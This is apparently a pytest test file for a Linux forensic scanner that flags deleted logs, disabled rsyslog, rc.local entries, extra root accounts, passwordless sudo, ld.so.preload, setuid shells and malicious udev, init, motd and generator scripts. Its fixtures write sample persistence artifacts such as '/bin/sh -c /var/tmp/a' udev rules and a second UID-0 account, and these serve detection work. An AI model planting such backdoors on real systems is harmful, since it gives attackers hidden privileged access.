def test_missing_logs_of_a_system_with_rsyslog_switched_off_are_a_gap(artifacts, host, logs):
    # Whoever deletes the logs can also switch it off
    (host / "etc/systemd/system/rsyslog.service").symlink_to("/dev/null")
    for name in ("auth.log", "syslog"):
        (logs / name).unlink()
    entries = artifacts()[2]["not_analyzed"]
    assert {entry["path"] for entry in entries} == {"/var/log/auth.log", "/var/log/syslog"}
    assert all("rsyslog is switched off" in entry["reason"] for entry in entries)


@pytest.mark.parametrize("name", ["auth.log", "syslog", "wtmp"])
def test_a_log_that_was_empty_for_several_rotations_is_not_a_gap(artifacts, logs, monkeypatch, name):
    os.replace(logs / name, logs / f"{name}-20251201")
    (logs / f"{name}-20251208").touch()  # Has its name since its own rotation, and was made at the one before
    os.utime(logs / f"{name}-20251208", (time.time() - 7 * 86400,) * 2)
    (logs / name).touch()
    changed = {f"{name}-20251201": time.time() - 14 * 86400}
    stat = os.stat

    def with_other_ctime(path, *args, **kwargs):
        result = stat(path, *args, **kwargs)
        ctime = changed.get(os.path.basename(path)) if isinstance(path, (str, os.PathLike)) else None
        return os.stat_result([*result[:9], ctime]) if ctime else result

    monkeypatch.setattr(os, "stat", with_other_ctime)
    assert gaps(artifacts) == set()
    os.utime(logs / f"{name}-20251208")  # Emptied together with the log
    assert gaps(artifacts) == {f"/var/log/{name}"}


def test_an_attack_in_rc_local_is_shown(artifacts, host):
    (host / "etc/rc.local").write_text("#!/bin/sh\n/tmp/a\nexit 0\n")
    _, [(severity, rule, path, description)], raw = artifacts()
    assert (severity, rule, path, description.endswith(": /tmp/a")) == ("high", "rc-local-modified", "/etc/rc.local", True)
    assert raw["startup_scripts"] == [{"path": path, "commands": ["/tmp/a", "exit 0"], "commands_not_listed": 0}]


@pytest.mark.parametrize("path", ["usr/sbin/rsyslogd", "etc/rsyslog.d/50-default.conf"])
def test_a_system_without_traditional_logs_has_no_gap(artifacts, host, logs, path):
    for name in (path, "var/log/auth.log", "var/log/syslog"):
        (host / name).unlink()
    assert gaps(artifacts) == set()


def test_other_names_of_logs_are_known(artifacts, host, logs):
    (host / "etc/rsyslog.d/50-default.conf").unlink()
    (host / "etc/rsyslog.conf").write_text(
        '*.info action(type="omfile" file="/var/log/messages")\nauthpriv.* /var/log/secure\n'
    )
    for name in ("auth.log", "syslog"):
        (logs / name).unlink()
    (logs / "messages").write_text(LOG_LINE)
    assert gaps(artifacts) == {"/var/log/secure"}


def test_an_image_that_was_never_started_has_no_gap(artifacts, host, logs):
    for name in ("auth.log", "syslog", "wtmp"):
        (logs / name).write_bytes(b"")
    for text in ("", "uninitialized\n"):
        (host / "etc/machine-id").write_text(text)
        assert gaps(artifacts) == set()


@pytest.mark.parametrize("path, uid", [("etc/passwd", "0"), ("etc/passwd", " 00"), ("usr/lib/passwd", "+0")])
@pytest.mark.parametrize("shell", ["/bin/bash", "/usr/sbin/nologin"])
def test_a_second_account_of_root_is_found(artifacts, host, path, uid, shell):
    for name in (path, "root/.bashrc"):
        (host / name).parent.mkdir(parents=True, exist_ok=True)
        (host / name).touch()
    with open(host / path, "a") as accounts:
        accounts.write(f"root:x:0:0:root:/root:/bin/bash\n#old:x:0:0::/:\nsys2:x:{uid}:0::/:{shell}\n")
    status, [(severity, rule, file, description)], _ = artifacts()
    assert (status, severity, rule, file) == ("success", "high", "root-account", f"/{path}")
    assert "'sys2'" in description


@pytest.mark.parametrize("rule, is_found", [
    ("Defaults !authenticate", True),
    ("Defaults:a env_reset, ! authenticate", True),
    ("Defaults authenticate", False),
    ("Defaults !lecture", False),
    ("# Defaults !authenticate", False),
])
def test_sudo_without_authentication_is_found(artifacts, host, rule, is_found):
    (host / "etc/sudoers").write_text(f"{rule}\nroot ALL=(ALL:ALL) ALL\n")
    assert [(rule, path) for _, rule, path, _ in artifacts()[1]] == [("sudoers-nopasswd", "/etc/sudoers")] * is_found


def test_a_library_that_all_programs_load_is_found(artifacts, host):
    (host / "etc/ld.so.preload").write_text("# comment\n\n")
    assert artifacts()[1] == []
    (host / "etc/ld.so.preload").write_text("# comment\n/usr/lib/libx.so\n")
    [(severity, rule, path, description)] = artifacts()[1]
    assert (severity, rule, path) == ("high", "ld-so-preload", "/etc/ld.so.preload")
    assert description.endswith(": /usr/lib/libx.so")


def program(path, content=b"program", mode=0o4755):
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_bytes(content)
    os.chmod(path, mode)


@pytest.mark.parametrize("path, content", [
    ("usr/bin/rootbash", b"x"),
    ("usr/local/bin/.sh", b"x"),
    ("usr/bin/dash", b"x"),
    ("usr/bin/find", b"x"),
    ("opt/helper", b"shell"),  # The content of /bin/bash
    ("var/lib/helper", b"shell"),
    ("tmp/a", b"x"),
    ("var/tmp/x/a", b"x"),
    ("home/a/a", b"x"),
    ("root/a", b"x"),
])
def test_a_setuid_shell_is_found(artifacts, host, path, content):
    program(host / "usr/bin/bash", b"shell", 0o755)
    (host / "bin").symlink_to("usr/bin")
    program(host / path, content)
    status, [(severity, rule, file, _)], raw = artifacts()
    assert (status, severity, rule, file) == ("success", "high", "setuid-shell", f"/{path}")
    assert raw["setuid_programs"] == [f"/{path}"]


def test_too_many_places_for_setuid_programs_are_reported(host, monkeypatch, make_tool):
    for directory in ("tmp", "var/tmp"):
        for n in range(4):
            program(host / directory / f"d{n}" / "a", mode=0o755)
    tool, module = make_tool("evidence-miner")
    monkeypatch.setattr(module, "MAX_OPEN_DIRECTORIES", 3)
    tool.run()
    assert [path for path, _ in tool._not_analyzed] == ["/tmp", "/var/tmp"]


def test_ordinary_setuid_programs_are_only_listed(artifacts, host):
    program(host / "usr/bin/bash", b"shell", 0o755)
    usual = ["su", "sudo", "chsh", "chfn", "passwd", "newgrp", "gpasswd",
             "mount", "umount", "pkexec", "fusermount3", "crontab", "rsh", "at", "ntfs-3g"]
    for name in usual:
        program(host / "usr/bin" / name)
    program(host / "usr/bin/ssh-agent", mode=0o2755)
    (host / "bin").symlink_to("usr/bin")
    (host / "etc/passwd").write_text("root:x:0:0::/root:/bin/bash\nbin:x:1:1:bin:/usr/bin:/sbin/nologin\n")
    (host / "root").mkdir()
    (host / "root/.bashrc").touch()
    status, findings, raw = artifacts()
    assert (status, findings) == ("success", [])
    assert sorted(raw["setuid_programs"]) == sorted(f"/usr/bin/{name}" for name in usual)


@pytest.mark.parametrize("path, text, rule", [
    ("etc/udev/rules.d/99-x.rules", 'ACTION=="add", RUN+="{}"\n', "udev-rule"),
    ("usr/lib/udev/rules.d/60-x.rules", 'ACTION=="add", \\\n  IMPORT{{program}}="{}"\n', "udev-rule"),
    ("usr/lib/udev/rules.d/60-x.rules", 'ACTION=="add", R\\\n  UN+="/bin/sh -c /v\\\nar/tmp/a"\n', "udev-rule"),
    ("usr/lib/udev/rules.d/60-x.rules", 'RUN+="/bin/sh -c /v\\\n# comment\nar/tmp/a"\n', "udev-rule"),
    ("etc/init.d/x", "#!/bin/sh\n{}\n", "init-script"),
    ("etc/update-motd.d/00-header", "#!/bin/sh\n{}\n", "motd-script"),
    ("etc/systemd/system-generators/x", "#!/bin/sh\n{}\n", "systemd-generator"),
    ("usr/lib/systemd/user-environment-generators/x", "#!/bin/sh\n{}\n", "systemd-generator"),
])
def test_a_script_of_an_attacker_is_found(artifacts, host, path, text, rule):
    (host / path).parent.mkdir(parents=True)
    (host / path).write_text(text.format("/bin/sh -c /var/tmp/a"))
    status, [(severity, name, file, description)], raw = artifacts()
    assert (status, severity, name, file) == ("success", "high", rule, f"/{path}")
    assert "/var/tmp/a" in description
    assert raw["other_automation"] == [{"path": f"/{path}", "commands": ["/bin/sh -c /var/tmp/a"], "commands_not_listed": 0}]


@pytest.mark.parametrize("path, text, rule, severities", [
    ("etc/udev/rules.d/99-x.rules", 'RUN+="/usr/local/bin/a"\n', "udev-rule", ["medium"]),
    ("etc/udev/rules.d/99-x.rules", 'PROGRAM=="a %k", RUN{builtin}+="kmod load a"\n', "udev-rule", ["medium"]),
    ("etc/udev/rules.d/99-x.rules", '#RUN+="a"\nRUN{builtin}+="kmod load a", IMPORT{db}="A"\n', "udev-rule", []),
    ("etc/udev/rules.d/70-snap.x.rules", 'TAG=="snap_x", RUN+="/usr/lib/snapd/snap-device-helper $env{ACTION} x"\n', "udev-rule", []),
    ("usr/lib/udev/rules.d/60-x.rules", 'RUN+="/usr/bin/a"\n', "udev-rule", []),
    ("etc/init.d/x", "#!/bin/sh\nwget -q https://example.org\n", "init-script", []),
    ("etc/update-motd.d/99-x", "#!/bin/sh\necho hello\n", "motd-script", ["low"]),
    ("etc/update-motd.d/50-motd-news", "#!/bin/sh\nwget -O- https://motd.ubuntu.com\n", "motd-script", []),
    ("etc/systemd/system-generators/x", "\x7fELF", "systemd-generator", ["medium"]),
    ("usr/lib/systemd/system-generators/x", "#!/bin/sh\ncurl https://example.org\n", "systemd-generator", []),
])
def test_other_scripts_are_noted_if_they_are_unusual(artifacts, host, path, text, rule, severities):
    (host / path).parent.mkdir(parents=True)
    (host / path).write_text(text)
    status, findings, _ = artifacts()
    assert (status, [(severity, name) for severity, name, *_ in findings]) == ("success", [(s, rule) for s in severities])


def test_a_masked_generator_is_ordinary(artifacts, host):
    (host / "etc/systemd/system-generators").mkdir()
    (host / "etc/systemd/system-generators/x").symlink_to("/dev/null")
    assert artifacts()[:2] == ("success", [])


def test_programs_among_the_generators_are_not_read_as_text(artifacts, host):
    program(host / "usr/lib/systemd/system-generators/x", b"\x7fELF\0/tmp/a; /tmp/a\n" + b"a" * 11 * MB, 0o755)
    status, findings, raw = artifacts()
    assert (status, findings) == ("success", [])
    path = "/usr/lib/systemd/system-generators/x"
    assert raw["other_automation"] == [{"path": path, "commands": [], "commands_not_listed": 0}]
